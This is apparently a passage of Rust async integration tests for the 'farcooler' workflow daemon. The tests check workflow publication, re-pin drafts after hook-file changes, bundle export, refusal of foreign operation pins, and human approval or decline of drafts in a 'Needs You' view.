    req.payload = Some(request::Payload::TaskNoteAppend(pb::TaskNoteAppend {
        task_id: bytes::Bytes::copy_from_slice(card.as_bytes()), kind: pb::TaskNoteKind::Answer as i32,
        body: words, extra_json: String::new(), supersedes: None, actor: String::new(),
    }));
    assert!(matches!(phone.handle(req).await.outcome, Some(pb::response::Outcome::Result(_))));
    settles(&host, card, TaskStatus::Done).await;
    // The closed approval card is not the new publication's announcement.
    let mut changed = None;
    let mut needs_you = false;
    let notice = tokio::time::timeout(std::time::Duration::from_secs(8), async {
        loop {
            match events.recv().await.unwrap().payload {
                Some(pb::event::Payload::TaskChanged(t)) if t.task_id.as_ref() != card.as_bytes() => changed = Some(t.task_id),
                Some(pb::event::Payload::NeedsYouChanged(_)) => needs_you = true,
                Some(pb::event::Payload::Notice(n)) if n.task_id.as_ref() != card.as_bytes() => break n,
                _ => (),
            }
        }
    }).await.expect("owner never received the publication notice");
    assert_eq!(changed.as_deref(), Some(notice.task_id.as_ref()), "publication task was not announced");
    assert!(needs_you, "clients were not told to refresh Needs You");
    assert_eq!(notice.event, "new");
    assert!(notice.member.is_empty() && notice.author.is_empty(), "owner must hear the publication");
    let task = host.service.store.get_task(Uuid::from_slice(&notice.task_id).unwrap()).unwrap();
    assert_eq!(task.status, TaskStatus::Done);
    assert!(host.service.store.notes_for(task.id, None).unwrap().iter().any(|n| n.body.contains("Gate every push.")));
    drop(link);
    host.close().await;
}

/// ov-1259: an app update that writes the engine's hooks differently never changes the file a published workflow
/// pins, so its runs keep launching on it, and at start the engine files the re-pin draft for a person itself, once.
/// `workflow get` says the re-pinned adapter, which `workspace re-pin` and `landing-template` draft on.
#[tokio::test]
async fn an_update_that_changes_the_engines_hooks_files_a_repin_draft_and_strands_nothing() {
    use farcooler_protocol::workflow_config::{NoticePoint, NotificationPolicy};

    if as_a_person("an_update_that_changes_the_engines_hooks_files_a_repin_draft_and_strands_nothing").await { return; }
    let (dir, mut config) = configured().await;
    let host = Host::open(dir.path()).await;
    let (ws, mut link) = (host.workspace, host.connect().await);
    // What an older build wrote, at the name it used: the same hooks, laid out differently.
    let engine = host.service.root_dir().join("workflow").canonicalize().unwrap().join("h.sock");
    let older = host.service.root_dir().join("workflow-claude-hooks.json");
    let text = format!("{}\n", serde_json::to_string(&farcooler_daemon::hook_install::claude_settings(&engine)).unwrap());
    std::fs::write(&older, &text).unwrap();
    let pinned = farcooler_daemon::workflow_runtime::LaunchFile { path: older.canonicalize().unwrap(), digest: farcooler_workflow::digest(&text.as_bytes().to_vec()) };
    config.harness = CodingHarness::Native { preset: "claude".into(), settings: Some(pinned.clone()), project_hooks: None, codex_hooks: None,
        plugin_dir: None, prompt: "Work the ticket.".into(), process: CodingCommand { argv: vec![], environment: Default::default(), timeout_ms: 60_000 } };
    let live = bundle(&config, "ticket-push", "make check");
    let state = call(&mut link, ws, Action::Get).await;
    let notices = NotificationPolicy { points: [NoticePoint::StageChanged].into() };
    let receipt = call(&mut link, ws, Action::Publish { reason: None, notifications: Some(notices.clone()), adapter: Some(Box::new(live.adapter.clone())), expected_pin: None,
        definition: live.definition.clone(), mutation: Mutation { id: "older".into(), revision: state["state"]["revision"].as_u64().unwrap_or(0), epoch: 1, sequence: 1 } }).await;
    assert!(receipt.pointer("/receipt/result/Ok").is_some(), "{receipt}");
    let published = pin(&host);

    let filed = farcooler_daemon::workflow_starter::file_repin_drafts(&host.service, &host.watcher);
    assert_eq!(filed.len(), 1, "one draft for the one workspace");
    let farcooler_protocol::workflow_config::AdapterConfiguration::Coding(next) = &filed[0].adapter;
    let CodingHarness::Native { settings: Some(fresh), .. } = &next.harness else { panic!("{:?}", next.harness) };
    assert!(fresh.path != pinned.path && fresh.digest != pinned.digest, "the draft moves to this build's file: {fresh:?}");
    // Only the pin changes: the definition is the one the new adapter drafts, which names its pin in every step.
    assert_eq!(filed[0].definition, bundle(next, "ticket-push", "make check").definition);
    assert_ne!(filed[0].definition, live.definition);
    assert_eq!(filed[0].reason, farcooler_daemon::workflow_starter::REPIN_REASON);
    // The pinned file is as it was published, so every item pinned to it still launches; nothing was published.
    assert_eq!(farcooler_workflow::digest(&std::fs::read(&pinned.path).unwrap()), pinned.digest);
    assert_eq!(pin(&host), published);
    let card = host.service.store.get_task(filed[0].task.unwrap()).unwrap();
    assert_eq!(card.status, TaskStatus::NeedsDecision, "a person approves it");
    // Not asked again while it waits, nor at the next start.
    assert!(farcooler_daemon::workflow_starter::file_repin_drafts(&host.service, &host.watcher).is_empty());

    let got = call(&mut link, ws, Action::Get).await;
    assert_eq!(got["repinned_adapter"]["config"]["harness"]["Native"]["settings"]["digest"], serde_json::json!(fresh.digest), "{got}");
    assert_eq!(got["repinned_definition"], serde_json::json!(filed[0].definition), "{got}");
    let (_, words) = asked(&host, card.id);
    say(&mut link, card.id, pb::TaskNoteKind::Answer, "user", &words).await;
    settles(&host, card.id, TaskStatus::Done).await;
    let current = host.service.store.workflow_configuration(&ws.to_string()).unwrap().unwrap();
    assert_eq!(current.definition, filed[0].definition);
    assert_eq!(current.adapter.as_ref(), Some(&filed[0].adapter));
    assert_eq!(current.notifications, Some(notices));
    drop(link);
    host.close().await;
}

#[tokio::test]
async fn ov1456_bundle_exports_live_settings_and_can_draft_a_change() {
    if as_a_person("ov1456_bundle_exports_live_settings_and_can_draft_a_change").await { return; }
    let (dir, config) = configured().await;
    let host = Host::open(dir.path()).await;
    let (ws, mut link) = (host.workspace, host.connect().await);
    let live = bundle(&config, "ticket-push", "make check");
    let receipt = call(&mut link, ws, Action::Publish {
        reason: None, notifications: None, adapter: Some(Box::new(live.adapter.clone())),
        expected_pin: None, definition: live.definition.clone(),
        mutation: Mutation { id: "live".into(), revision: 0, epoch: 1, sequence: 1 },
    }).await;
    assert!(receipt.pointer("/receipt/result/Ok").is_some(), "{receipt}");
    let published = pin(&host);
    let revision = host.service.store.workflow_state_revision(&ws.to_string()).unwrap().unwrap_or(0);
    let tracked = call(&mut link, ws, Action::Track {
        mutation: Mutation { id: "track".into(), revision, epoch: 1, sequence: 2 },
        item: "history".into(), column: None,
    }).await;
    assert!(tracked.pointer("/receipt/result/Ok").is_some(), "{tracked}");
    let mut state = host.service.store.workflow_state(&ws.to_string()).unwrap().unwrap();
    state.seen.extend((0..4000).map(|n| format!("{n}-{}", "history".repeat(42))));
    let frame_cap = farcooler_protocol::MAX_CONTROL_ENVELOPE_BYTES;
    assert!(serde_json::to_vec(&state).unwrap().len() > frame_cap);
    host.service.store.workflow_state_for_tests(&state).unwrap();

    let mut req = farcooler_transport::request("workflow.get");
    req.target_resource_id = Some(bytes::Bytes::copy_from_slice(ws.as_bytes()));
    req.payload = Some(request::Payload::WorkflowCommand(pb::WorkflowCommand { schema: 1, json: r#"{"action":"Get"}"#.into() }));
    // The legacy read now bounds retained history too. Bundle export still
    // returns the exact published definition and adapter on their own.
    let result::Value::WorkflowReply(full) = link.call(req.clone()).await.unwrap().value.unwrap() else { panic!("wrong result") };
    assert!(full.json.len() < frame_cap);
    let full: serde_json::Value = serde_json::from_str(&full.json).unwrap();
    assert_eq!(full["state"]["revision"], state.revision);
    assert_eq!(full["configuration"]["pin"].as_str(), published.as_deref());
    req.accepts.push(farcooler_protocol::workflow_commands::BUNDLE_VIEW.into());
    let result::Value::WorkflowReply(reply) = link.call(req).await.unwrap().value.unwrap() else { panic!("wrong result") };
    assert!(reply.json.len() < 60 * 1024);
    let exported: lt::Bundle = serde_json::from_str(&reply.json).unwrap();
    assert_eq!(exported, live);
    use farcooler_daemon::workflow_runtime::CodingConfigExt;
    use farcooler_protocol::workflow_config::AdapterConfiguration;
    use farcooler_workflow::{StageKind, Target};
    let AdapterConfiguration::Coding(before) = exported.adapter;
    let mut after = before.clone();
    after.checks.push(CodingCommand {
        argv: vec!["/bin/sh".into(), "-c".into(), "scripts/lane-gate.py --quick-only".into()],
        environment: Default::default(), timeout_ms: 600_000,
    });
    let mut definition = farcooler_daemon::workflow_starter::repin_definition(&exported.definition, &before, &after).unwrap();
    let mut quick = after.stage("quick-checks", StageKind::Check, "coding-check/v1", &(after.checks.len() - 1).to_string());
    quick.routes.insert("rejected".into(), Target::Step("build".into()));
    quick.limit = 4;
    let build = definition.stages.iter().position(|stage| stage.id == "build").unwrap();
    definition.stages.insert(build + 1, quick);
    let changed = lt::Bundle { definition, adapter: AdapterConfiguration::Coding(after) };
    let draft = propose(&mut link, ws, changed, "Run quick checks after Build.").await;
    assert_eq!(draft["draft"]["state"], "pending");
    assert_eq!(host.service.store.get_task(card_of(&draft)).unwrap().status, TaskStatus::NeedsDecision);
    assert_eq!(pin(&host), published);
    drop(link);
    host.close().await;
}

#[tokio::test]
async fn ov1456_draft_refusal_names_the_stage_and_operation_pin() {
    if as_a_person("ov1456_draft_refusal_names_the_stage_and_operation_pin").await { return; }
    let (dir, config) = configured().await;
    let host = Host::open(dir.path()).await;
    let (ws, mut link) = (host.workspace, host.connect().await);
    let mut bad = bundle(&config, "ticket-push", "make check");
    let stage = &mut bad.definition.stages[0];
    let stage_id = stage.id.clone();
    stage.operation.arguments[0] = "foreign-pin".into();
    let action = Action::Propose { reason: "Check the draft.".into(), definition: bad.definition, adapter: Box::new(bad.adapter) };
    let mut req = farcooler_transport::request(action.method());
    req.target_resource_id = Some(bytes::Bytes::copy_from_slice(ws.as_bytes()));
    req.payload = Some(request::Payload::WorkflowCommand(pb::WorkflowCommand { schema: 1, json: serde_json::to_string(&action).unwrap() }));
    let refusal = link.call(req).await.unwrap_err().to_string();
    assert!(refusal.contains(&stage_id) && refusal.contains("operation.arguments[0]")
        && refusal.contains("adapter pin"), "{refusal}");
    assert!(!refusal.contains("foreign-pin"), "{refusal}");
    drop(link);
    host.close().await;
}

fn ov1468_live(host: &Host, config: &CodingConfig) -> lt::Bundle {
    use farcooler_workflow::{Target, scheduling::{Budget, StartPolicy}};

    let mut config = config.clone();
    let hooks = |name| {
        let path = config.repository.join(name);
        std::fs::write(&path, b"{}").unwrap();
        farcooler_daemon::workflow_runtime::LaunchFile {
            path, digest: farcooler_workflow::digest(&b"{}".to_vec()),
        }
    };
    // Put the engine's Codex hooks outside the repository, as on the live runner.
    let codex_path = config.repository.parent().unwrap().join("codex-settings.json");
    std::fs::write(&codex_path, b"{}").unwrap();
    config.harness = CodingHarness::Native {
        preset: "claude".into(), settings: Some(hooks("claude-settings.json")), project_hooks: None,
        codex_hooks: Some(farcooler_daemon::workflow_runtime::LaunchFile {
            path: codex_path, digest: farcooler_workflow::digest(&b"{}".to_vec()),
        }),
        plugin_dir: None, prompt: "Work the ticket.".into(),
        process: CodingCommand { argv: vec![], environment: Default::default(), timeout_ms: 60_000 },
    };
    let mut live = lt::template("batched-push", &config, &["scripts/landing-gate".into()],
        &[lt::Extra::Agent], &Options {
            batch: Some(32), routes: vec!["services/site/public/**=ask".into()], ..Options::default()
        }).unwrap();
    live.definition.start_policy = Some(StartPolicy {
        columns: ["todo".into()].into(), budget: Budget::Fixed(4), files: Default::default(),
        dependencies: Default::default(), rotate_models: false, auto_queue: true,
    });
    for models in live.definition.models.values_mut() {
        models.insert(0, "codex:gpt-6.2-sol".into());
    }
    live.definition.stages.iter_mut().find(|stage| stage.id == "gate-0").unwrap().limit = 3;
    let landing = live.definition.groups.get_mut("landing").unwrap();
    // The saved live bundle waits for CI after pushing to main.
    landing.steps.retain(|stage| stage.id != "candidate");
    let ci = landing.steps.iter().position(|stage| stage.id == "ci").unwrap();
    let mut ci = landing.steps.remove(ci);
    ci.operation.arguments[3] = "10800000".into();
    landing.steps.push(ci);
    for (stage, limit) in landing.steps.iter_mut().zip([4, 3, 3, 2]) {
        stage.limit = limit;
    }
    let base = &mut landing.steps[0];
    base.operation.arguments[3] = "43200000".into();
    base.max_attempts = 5;
    base.routes.insert("timeout".into(), Target::Step(base.id.clone()));
    live.definition.validate_detailed().unwrap();

    // Seed the selected baseline in the scratch fixture without a publication or approval.
    use rusqlite::{Connection, params};
    let db = Connection::open(host.service.root_dir().join("farcooler.db")).unwrap();
    let definition_pin = live.definition.pin();
    let pin = farcooler_store::workflow_publication::configuration_pin(&live.definition, Some(&live.adapter));
    db.execute("INSERT INTO workflow_definitions VALUES (?1, ?2)",
        params![definition_pin, serde_json::to_string(&live.definition).unwrap()]).unwrap();
    db.execute("INSERT INTO workflow_bundles VALUES (?1, ?2, ?3)",
        params![pin, definition_pin, serde_json::to_string(&live.adapter).unwrap()]).unwrap();
    db.execute("INSERT INTO workflow_bundle_selections VALUES (?1, ?2)",
        params![host.workspace.to_string(), pin]).unwrap();
    live
}

fn ov1468_with_checks(live: &lt::Bundle) -> lt::Bundle {
    use farcooler_daemon::workflow_runtime::CodingConfigExt;
    use farcooler_protocol::workflow_config::AdapterConfiguration;
    use farcooler_workflow::{StageKind, Target};

    let mut edited = live.clone();
    let AdapterConfiguration::Coding(original) = &live.adapter;
    let AdapterConfiguration::Coding(config) = &mut edited.adapter;
    for (offset, (id, mode)) in [("quick-checks", "--quick-only"), ("clippy", "--clippy-only")].into_iter().enumerate() {
        let index = config.checks.len();
        config.checks.push(CodingCommand {
            argv: ["/usr/bin/env", "python3", "scripts/lane-gate.py", mode].map(String::from).into(),
            environment: Default::default(), timeout_ms: 600_000,
        });
        let mut stage = original.stage(id, StageKind::Check, "coding-check/v1", &index.to_string());
        stage.routes.insert("rejected".into(), Target::Step("build".into()));
        stage.limit = 4;
        edited.definition.stages.insert(2 + offset, stage);
    }
    edited
}

#[tokio::test]
async fn ov1468_live_plus_checks_files_with_stale_or_placeholder_pins() {
    if as_a_person("ov1468_live_plus_checks_files_with_stale_or_placeholder_pins").await { return; }
    let (dir, config) = configured().await;
    let host = Host::open(dir.path()).await;
    let live = ov1468_live(&host, &config);
    let selected = pin(&host);
    let mut link = host.connect().await;
    let edited = ov1468_with_checks(&live);
    let farcooler_protocol::workflow_config::AdapterConfiguration::Coding(config) = &edited.adapter;

    let expected_pin = config.pin();
    let mut expected = edited.definition.clone();
    for stage in expected.stages.iter_mut().chain(expected.groups.values_mut().flat_map(|g| &mut g.steps)) {
        stage.operation.arguments[0] = expected_pin.clone();
    }
    for placeholder in [false, true] {
        let mut input = edited.clone();
        if placeholder {
            for stage in input.definition.stages.iter_mut().chain(input.definition.groups.values_mut().flat_map(|g| &mut g.steps)) {
                stage.operation.arguments[0].clear();
            }
        }
        let reply = propose(&mut link, host.workspace, input, "Add two pre-review checks.").await;
        assert_eq!(reply["draft"]["state"], "pending");
        let id = reply["draft"]["id"].as_str().unwrap();
        let draft = farcooler_daemon::workflow_drafts::get(&host.service, id).unwrap().unwrap();
        assert_eq!(draft.definition, expected);
        assert_eq!(draft.adapter, edited.adapter);
        assert_eq!(draft.expected_pin, selected);
        assert_eq!(pin(&host), selected);

        let card = asked(&host, card_of(&reply)).0.body;
        for summary in [draft.summary.as_str(), card.split("\n\nTo publish").next().unwrap()] {
            let fields = summary.split_once("Field changes (environment values hidden):\n").unwrap().1;
            let paths: std::collections::BTreeSet<_> = fields.lines().map(|line| {
                let path = line.split('`').nth(1).unwrap();
                path.split('/').take(if path.starts_with("/adapter/") { 5 } else { 4 }).collect::<Vec<_>>().join("/")
            }).collect();
            assert_eq!(paths, ["/adapter/config/checks/1", "/adapter/config/checks/2",
                "/definition/stages/2", "/definition/stages/3"].map(String::from).into(), "{fields}");
        }
    }
    drop(link);
    host.close().await;
}

#[tokio::test]
async fn ov1468_refuses_a_foreign_operation_pin_even_when_the_adapter_changed() {
    if as_a_person("ov1468_refuses_a_foreign_operation_pin_even_when_the_adapter_changed").await { return; }
    let (dir, config) = configured().await;
    let host = Host::open(dir.path()).await;
    let live = ov1468_live(&host, &config);
    let mut link = host.connect().await;
    let mut edited = ov1468_with_checks(&live);
    edited.definition.groups.get_mut("landing").unwrap().steps[0].operation.arguments[0] = "foreign-pin".into();
    let action = Action::Propose { reason: "Check the draft.".into(), definition: edited.definition, adapter: Box::new(edited.adapter) };
    let mut req = farcooler_transport::request(action.method());
    req.target_resource_id = Some(bytes::Bytes::copy_from_slice(host.workspace.as_bytes()));
    req.payload = Some(request::Payload::WorkflowCommand(pb::WorkflowCommand { schema: 1, json: serde_json::to_string(&action).unwrap() }));
    let refusal = link.call(req).await.unwrap_err().to_string();
    for text in ["landing", "base", "operation.arguments[0]", "adapter pin"] {
        assert!(refusal.contains(text), "{refusal}");
    }
    assert!(farcooler_daemon::workflow_drafts::list(&host.service, Some(host.workspace)).is_empty());
    drop(link);
    host.close().await;
}

/// Needs You's item for `card`, as the web reads it, if it is there.
async fn needs(session: &farcooler_client::session::Session, card: Uuid) -> Option<serde_json::Value> {
    session.needs_you().await.unwrap()["items"].as_array().unwrap().iter()
        .find(|item| item["task"]["id"] == card.to_string().as_str()).cloned()
}
/// A press of one of that item's answers: the card's `task.note`, as the person at this client.
async fn answer(session: &farcooler_client::session::Session, card: Uuid, body: &str) {
    session.task_note(farcooler_client::session::task_note_append(card, pb::TaskNoteKind::Answer, body)).await.unwrap();
}

/// ov-1486: the web over a real session and a real runner. A signed-in person reads a draft whole in Needs You,
/// declines one and approves another, then closes a failed landing from its ⋯ menu.
#[tokio::test]
async fn ov1486_a_person_decides_a_draft_in_needs_you_and_closes_a_landing() {
    if as_a_person("ov1486_a_person_decides_a_draft_in_needs_you_and_closes_a_landing").await { return; }
    let (dir, config) = configured().await;
    let host = Host::open(dir.path()).await;
    let (ws, mut link) = (host.workspace, host.connect().await);
    let session = farcooler_client::session::Session::connect_local(&host.socket).await.unwrap();

    let first = propose(&mut link, ws, bundle(&config, "ticket-push", "make lint"), "Lint first.").await;
    let card = card_of(&first);
    let item = needs(&session, card).await.expect("the draft waits in Needs You");
    let (ask, words) = asked(&host, card);
    let (headline, rest) = ask.body.split_once("\n\n").expect("a headline, then the detail");
    assert_eq!(item["question"], format!("{headline} · owner decides: {words} or decline\n\n{rest}"), "the whole question, not a cut of it");
    assert_eq!(item["actions"].as_array().unwrap().iter().map(|a| a["id"].as_str().unwrap()).collect::<Vec<_>>(), [words.as_str(), "decline"]);
    answer(&session, card, "decline").await;
    settles(&host, card, TaskStatus::Cancelled).await;
    assert_eq!(pin(&host), None, "declining publishes nothing");
    assert_eq!(needs(&session, card).await, None);
    answer(&session, card, &words).await;
    tokio::time::sleep(std::time::Duration::from_millis(200)).await;
    assert_eq!(pin(&host), None, "a declined draft can't be approved");

    let second = propose(&mut link, ws, bundle(&config, "ticket-push", "make check"), "Gate every push on make check.").await;
    let card = card_of(&second);
    let item = needs(&session, card).await.expect("the second draft");
    answer(&session, card, item["actions"][0]["id"].as_str().unwrap()).await;
    settles(&host, card, TaskStatus::Done).await;
    assert!(pin(&host).is_some(), "approving published it");

    // A failed landing, put in the engine's state as one that ended: nothing runs it.
    use farcooler_workflow::{Command, Definition, Grant, GroupOf, Input, Phase, State};
    let definition = Definition::coding();
    let mut state = host.service.store.workflow_state(&ws.to_string()).unwrap()
        .unwrap_or_else(|| State::empty(ws.to_string(), 1));
    let empty = State::empty(ws.to_string(), state.epoch);
    let input = Input { schema: empty.schema, id: "event".into(), workspace: empty.workspace.clone(), expected_revision: empty.revision,
        epoch: empty.epoch, source: "test".into(), source_sequence: 1, now_ms: 100, grant: Grant::Controller,
        landing_holds: Default::default(), busy_resources: Default::default(),
        command: Command::Enqueue { item: "group-7-a".into(), definition: definition.clone(), policy_pin: "policy".into(),
            resource: "group-7-a".into(), dependencies: Default::default(), initial_candidate: None } };
    let mut group = farcooler_workflow::step(&empty, &input).unwrap().state.items.remove("group-7-a").unwrap();
    group.group_of = Some(GroupOf { name: "landing".into(), pin: definition.pin() });
    group.phase = Phase::Failed;
    state.items.insert("group-7-a".into(), group);
    host.service.store.workflow_state_for_tests(&state).unwrap();

    let landing = farcooler_workflow::group_landing_id(&ws.to_string(), "group-7-a");
    let menu = session.workflow_call("landing.repairs", serde_json::json!({ "workspace": ws, "landing": landing, "failed": true }))
        .await.unwrap();
    let close = menu.as_array().unwrap().iter().find(|r| r["kind"] == "cancel").unwrap_or_else(|| panic!("{menu}"));
    let outcome = session.workflow_call("landing.repair", serde_json::json!({ "workspace": ws, "landing": landing,
        "press": { "item": close["item"], "kind": close["kind"], "guard": close["guard"] } })).await.unwrap();
    assert_eq!(outcome["ok"], true, "{outcome}");
    let after = host.service.store.workflow_state(&ws.to_string()).unwrap().unwrap();
    let group = after.items.get("group-7-a");
    assert!(group.is_none_or(|i| matches!(i.phase, Phase::Cancelling | Phase::Cancelled | Phase::Uncertain) && i.stopping.is_some()), "{group:?}");

    // A ticket in no landing whose worktree step lost its receipt, resolved from its own run (ov-1760). The step is only
    // in the state, so the runner's look finds no operation: its answer, not the client's, is what comes back.
    let mut state = after;
    let mut stuck = farcooler_workflow::step(&empty, &input).unwrap().state.items.remove("group-7-a").unwrap();
    stuck.phase = Phase::Uncertain;
    state.items.insert("one".into(), stuck);
    host.service.store.workflow_state_for_tests(&state).unwrap();
    let snapshot = session.workflow_call("workflow.snapshot", serde_json::json!({ "workspace": ws, "style": "web" })).await.unwrap();
    let run = snapshot["presentation"]["runs"].as_array().unwrap().iter().find(|r| r["item"] == "one").unwrap();
    let resolve = run["repairs"].as_array().unwrap_or_else(|| panic!("{run}")).iter().find(|r| r["kind"] == "resolve").unwrap();
    let press = |guard: serde_json::Value| serde_json::json!({ "workspace": ws, "selection": { "item": "one", "kind": "resolve", "guard": guard } });
    let answer = session.workflow_call("workflow.repair", press(resolve["guard"].clone())).await.unwrap();
    assert_eq!((answer["ok"].clone(), answer["message"].as_str()), (false.into(), Some("The runner didn’t do it.")), "{answer}");
    assert!(answer["detail"].as_str().is_some_and(|d| d.contains("pending effect")), "{answer}");
    let stale = session.workflow_call("workflow.repair", press("another row's".into())).await.unwrap();
    assert!(stale["message"].as_str().unwrap().starts_with("This changed since you looked"), "{stale}");
    drop((link, session));
    host.close().await;
}
